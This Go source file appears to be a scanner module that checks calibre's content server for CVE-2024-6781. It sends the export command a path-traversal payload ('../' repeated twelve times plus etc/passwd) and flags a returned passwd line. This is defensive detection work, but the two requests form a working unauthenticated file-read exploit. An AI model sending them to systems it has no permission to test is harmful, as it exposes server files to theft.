package apps

import (
	"bytes"
	"context"
	"encoding/json"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(CalibreExport{}) }

const ruleCalibreExport = "app.calibre.cve-2024-6781"

// CalibreExport checks calibre's content server for CVE-2024-6781 (before
// 7.16.0; some trackers say 7.15.0, which still has it): the calibredb
// export command, which the server runs for anyone as it is read-only,
// reads a book's "extra file" from a path joined to the book's folder
// unchecked, so ../ reads any file the server can.
//
// On calibre (its pages' <title>calibre), it asks the export command for
// the library's book ids, then for the first book's extra file
// ../../(...)/etc/passwd: a passwd line in the answer is the finding. Two
// POSTs of read-only commands. Validated on 7.14.0 and 7.16.0 in
// test/labs/calibre.
type CalibreExport struct{}

func (CalibreExport) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.calibre-export",
		Name: "calibre content server arbitrary file read (CVE-2024-6781)",
		Description: "On calibre's content server, asks the calibredb export command for a book's extra file " +
			"../(...)/etc/passwd: the file in the answer means anyone reads any file.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "calibre", "python", "disclosure"},
		Rules:         []string{ruleCalibreExport},
	}
}

func (CalibreExport) Run(ctx context.Context, env *engine.Env) error {
	calibre := false
	for _, ex := range pages(env) {
		if bytes.Contains(ex.Body, []byte("<title>calibre")) {
			calibre = true
			break
		}
	}
	if !calibre {
		return nil
	}
	endpoint := env.Target.ResolveReference(&url.URL{Path: "/cdb/cmd/export/0"}).String()
	run := func(args ...any) ([]byte, *finding.Evidence) {
		body, _ := json.Marshal(args)
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, bytes.NewReader(body))
		if err != nil {
			return nil, nil
		}
		req.Header.Set("Content-Type", "application/json")
		ex, err := env.HTTP.Do(req)
		if err != nil || ex.Response.StatusCode != http.StatusOK {
			return nil, nil
		}
		ev := ex.Evidence()
		ev.Payload = string(body)
		return ex.Body, &ev
	}
	raw, _ := run("all_ids")
	var ids struct {
		Result struct {
			V []int `json:"v"`
		} `json:"result"`
	}
	if raw == nil || json.Unmarshal(raw, &ids) != nil || len(ids.Result.V) == 0 {
		return nil
	}
	raw, ev := run("extra_file", ids.Result.V[0], strings.Repeat("../", 12)+"etc/passwd", "")
	var out struct {
		Result string `json:"result"`
	}
	if raw == nil || json.Unmarshal(raw, &out) != nil {
		return nil
	}
	m := passwdLine.FindString(out.Result)
	if m == "" {
		return nil
	}
	ev.Highlight = m
	ev.Data = map[string]string{"shown": "the export command read /etc/passwd as a book's extra file, without credentials"}
	env.Emit(finding.Finding{RuleID: ruleCalibreExport, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "extra_file", ParameterIn: "body"},
		Evidence: *ev})
	return nil
}
